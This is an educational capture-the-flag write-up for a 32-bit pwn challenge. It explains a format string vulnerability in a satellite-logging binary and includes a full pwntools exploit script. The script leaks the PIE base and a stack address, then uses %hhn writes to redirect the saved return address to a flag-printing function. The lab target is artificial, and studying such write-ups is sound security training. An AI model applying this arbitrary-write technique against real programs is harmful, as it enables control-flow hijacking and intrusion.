# Houston, we have a problem · Pwn · 300 pts

> **Archive Writeup** — detailed/educational (Markdown only; no `.tex`/`.pdf`, ADR-0003).

**Flag:** `boroCTF{wH@t_G0e3_uP_M8st_c0me_dOw4}`

## Challenge

> Comrade, we intercept American telemetry link. They say it's old "weather" satellite, rubbish I tell you. The Americans trust their logging system too much. Make it "lose its way" if you know what me saying. Just little tip to friend, make sure you always keep your END in mind.

**Remote:** `nc zlcf0m425j5v.boroctf.com 31673`  
**Handout:** `KH1.zip`

The hint "keep your END in mind" points to endianness — a classic little-endian 32-bit binary — and to the FITS format (whose header cards are padded to 80-byte records ending with an `END` card).

## Recon

`KH1.zip` unpacks to a 32-bit x86 ELF named `safe_satellite` (PIE, no stack canary, no NX enforcement in the relevant path, no FORTIFY). The binary emulates a satellite telemetry system with a menu:

- **Write log** — accepts a user string, stores it, then calls `write_log()` which does `fprintf(file, log_string)` — passing the user-controlled string directly as the **format argument** (no format literal), writing output into a FITS-format telemetry file.
- **Print logs** — opens the FITS file and dumps its content to stdout.

The FITS format stores records in 80-byte "cards"; the file ends with an `END` card. The `Print logs` path reads up to 80-byte log lines back out, so anything the format string emits that fits within 80 bytes is echoed back through `Print logs` — giving a **read-back channel** for format string leaks.

There is a function `emergency_orbit_realignment()` that is **never called** from normal control flow. It reads `./flag.txt` and prints it, but only when its argument `distance < 160`. The win condition is to redirect execution into `emergency_orbit_realignment` with a small `distance` value on the stack.

Protections:
- PIE: yes (base randomised)
- Stack canary: no
- NX: no (irrelevant — we use `%n` write, not shellcode)
- FORTIFY: no (so `%n` directives in `fprintf` work)

## Vulnerability / key insight

**Format string write primitive via `fprintf(file, user_string)`.**

The general pattern: whenever a C program passes attacker-controlled data as the *format string* argument to any `printf`-family function (including `fprintf`), the attacker can use `%n` (write the count of bytes printed so far to a pointed-to address) to achieve an arbitrary write. The key properties here:

1. **`%n` works** — no FORTIFY (`_FORTIFY_SOURCE`) means no `__printf_chk` guard that bans `%n`.
2. **Indirect argument access** (`%K$p`, `%K$hhn`) — the format string itself sits on the stack inside `write_log`'s buffer; the buffer's own bytes are reachable as format arguments at a predictable index from the stack pointer.
3. **Leak channel** — the FITS file is readable back through `Print logs`, so `%p` leaks show up on stdout.
4. **PIE leak via `%2$p`** — argument 2 of `fprintf`'s internal stack frame (after `file` and the format pointer) resolves to a code-section pointer, leaking the PIE base.
5. **Stack anchor via `%329$p`** — a long sweep of `%K$p` for $K = 1 \ldots 350$ revealed that argument 329 consistently holds `main`'s saved `ebp` (an absolute stack address). This is the "END" hint: endianness matters when placing 4-byte little-endian addresses into the buffer for `%hhn` targeting.

The arithmetic:

$$\text{pie\_base} = \text{leak}_2 - 0x3c4e$$

$$\text{emergency} = \text{pie\_base} + 0x3d91$$

$$\text{saved\_eip\_slot} = \text{anchor} - 0x6c \quad (\text{write\_log's saved return address})$$

$$\text{dist\_slot} = \text{saved\_eip\_slot} + 8 \quad (\text{the } distance \text{ argument to emergency after the ret})$$

The goal is to overwrite two locations with two dwords:
- `saved_eip_slot` ← `emergency` (4 bytes)
- `dist_slot` ← `0x00000001` (< 160, satisfies the guard)

## Exploitation

### Phase 1 — leak PIE base and stack anchor

A single `Write log` sends `b'X%2$p_%329$p'`. `Print logs` echoes the line; two hex values are parsed:

```python
write_log_full(io, b'X%2$p_%329$p')
out = print_logs(io)
leakline = [l for l in out.split(b'\n') if b'0x' in l][0]
hs = re.findall(rb'0x([0-9a-f]{1,8})', leakline)
base    = int(hs[0][:8], 16) - 0x3c4e
anchor  = int(hs[1][:8], 16)   # main's saved ebp
emergency        = base + 0x3d91
saved_eip_slot   = anchor - 0x6c
dist_slot        = saved_eip_slot + 8
```

### Phase 2 — arbitrary write with byte-wise `%hhn`

We need to write 8 bytes total across two non-contiguous 4-byte targets. The technique: place all 8 target addresses at the start of the format buffer (so they land at fixed argument indices starting at arg 6, after 1 pad byte `A`), then emit `%Nc%K$hhn` directives in ascending target-byte order. Each `%hhn` writes the low byte of the current printed-byte count to the pointed-to address. By sorting directives in ascending order of wanted byte value, the count is monotonically non-decreasing mod 256, and `(want - cur) & 0xff` gives the minimal padding needed.

Addresses must not contain `0x20` (space), since `fgets`/menu input is space-delimited. The payload is capped at `0x4f0` bytes and verified before sending.

```python
byte_targets = []
for i, b in enumerate(p32(1)):          # dist_slot: write 0x00000001
    byte_targets.append((dist_slot + i, b))
for i, b in enumerate(p32(emergency)):  # saved_eip_slot: write emergency addr
    byte_targets.append((saved_eip_slot + i, b))

addrs = b''.join(p32(a) for a, _ in byte_targets)
pad   = b'A'   # 1 pad byte so addresses start at arg6 boundary
base_arg = 6

order   = sorted(range(len(byte_targets)), key=lambda k: byte_targets[k][1])
printed = len(pad) + len(addrs)   # bytes printed before directives
cur     = printed
fmt     = b''
for k in order:
    want  = byte_targets[k][1]
    delta = (want - cur) & 0xff
    if delta:
        fmt += b'%' + str(delta).encode() + b'c'
    fmt += b'%' + str(base_arg + k).encode() + b'$hhn'
    cur  += delta

payload = pad + addrs + fmt
```

When `write_log` returns, the overwritten saved EIP causes the CPU to jump to `emergency_orbit_realignment`. The `distance` slot (now `1`) satisfies `distance < 160`, so the function opens `./flag.txt` and emits the flag. The binary then crashes or exits; `io.recvall()` collects the output.

### Final `solve.py`

```python
#!/usr/bin/env python3
# Houston, we have a problem - BoroCTF pwn
# Bug: write_log() does fprintf(file, log) -> format string vuln (output to FITS file,
#      but %n still gives an arbitrary write primitive). No fortify, no %n protection.
# Win: emergency_orbit_realignment() reads ./flag.txt when distance < 160 but is never called.
# Chain: leak PIE base (arg2) + a stack anchor (arg329 = main's saved ebp). Overwrite write_log's
#        saved return address (slot = arg329_value - 0x6c) with emergency() entry, and overwrite
#        the dword that becomes emergency's `distance` arg ([ebp+8] after the ret = slot+8) with a
#        small value (<160). When write_log returns -> emergency(distance<160) -> prints flag.
from pwn import *
import re, sys
context.arch = 'i386'; context.log_level = 'info'
REMOTE = 'remote' in sys.argv
HOST, PORT = 'zlcf0m425j5v.boroctf.com', 31673

def conn():
    return remote(HOST, PORT) if REMOTE else process('/tmp/run/safe_satellite', cwd='/tmp/run')

def write_log(io, p):
    io.recvuntil(b'> '); io.sendline(b'Write log')
    io.recvuntil(b'> '); io.sendline(p)
def write_log_full(io, p):
    write_log(io, p); io.recvuntil(b'Options:', timeout=8)
def print_logs(io):
    io.recvuntil(b'> '); io.sendline(b'Print logs'); return io.recvuntil(b'Options:', timeout=8)

io = conn()

# Phase 1 leak: base from arg2, stack anchor from arg329. Keep fprintf output short (<=80 bytes)
# so the FITS END card survives and Print logs can read the bytes back.
write_log_full(io, b'X%2$p_%329$p')
out = print_logs(io)
leakline = [l for l in out.split(b'\n') if b'0x' in l][0]
hs = re.findall(rb'0x([0-9a-f]{1,8})', leakline)
base           = int(hs[0][:8], 16) - 0x3c4e
anchor         = int(hs[1][:8], 16)      # = main's saved ebp (absolute stack addr)
emergency      = base + 0x3d91
saved_eip_slot = anchor - 0x6c           # = write_log's saved return address slot
dist_slot      = saved_eip_slot + 8
log.info('base=%#x emergency=%#x anchor=%#x saved_eip_slot=%#x',
         base, emergency, anchor, saved_eip_slot)

# Phase 2 write: overwrite saved ret -> emergency, and distance slot -> 1 (<160).
# Manual byte-wise fmtstr: 8 target byte-addresses placed at buffer start (args 6..13),
# directives emitted in ASCENDING target-byte order (so %hhn cumulative count never decreases).
# distance = 0x00000001, emergency = 0x40003d91
byte_targets = []
for i, b in enumerate(p32(1)):           # dist_slot bytes
    byte_targets.append((dist_slot + i, b))
for i, b in enumerate(p32(emergency)):   # saved_eip_slot bytes
    byte_targets.append((saved_eip_slot + i, b))

addrs = b''.join(p32(a) for a, _ in byte_targets)
assert b' ' not in addrs, 'space in addresses'

pad      = b'A'
base_arg = 6
order    = sorted(range(len(byte_targets)), key=lambda k: byte_targets[k][1])
printed  = len(pad) + len(addrs)
cur      = printed
fmt      = b''
for k in order:
    want  = byte_targets[k][1]
    delta = (want - cur) & 0xff
    if delta:
        fmt += b'%' + str(delta).encode() + b'c'
    fmt += b'%' + str(base_arg + k).encode() + b'$hhn'
    cur  += delta
payload = pad + addrs + fmt
assert b' ' not in payload and len(payload) <= 0x4f0, (len(payload), b' ' in payload)
log.info('payload len=%d', len(payload))

io.recvuntil(b'> '); io.sendline(b'Write log')
io.recvuntil(b'> '); io.sendline(payload)
data = io.recvall(timeout=10)
sys.stdout.write(data.decode(errors='replace'))
m = re.search(rb'boroCTF\{[^}]*\}', data)
if m: log.success('FLAG %s', m.group().decode())
else: log.failure('no flag')
```

Run: `python3 solve.py remote`

## Flag & lesson

`boroCTF{wH@t_G0e3_uP_M8st_c0me_dOw4}`

**Why it worked:** `fprintf(file, user_string)` without a format literal is a format string vulnerability. The FITS file I/O gave both a write sink (via `%n`/`%hhn`) and a read-back channel (via `Print logs`). With no stack canary and no FORTIFY, two format string interactions were enough: one to leak the PIE base and a stack pointer, one to overwrite the saved return address and a function argument simultaneously. The 32-bit calling convention made the `distance` argument trivially reachable at `saved_eip + 8`.

**General technique:** for format string bugs with a file-based sink, check whether the file is later read back — if so, `%p` leaks work exactly as in stdout bugs. Manual byte-wise `%hhn` (sort targets by wanted byte value, emit `%Nc` padding to advance the printed count, never exceed 255 per step) is the reliable path when the target bytes span a wide range or automated `fmtstr_payload` fails due to payload size or null constraints.
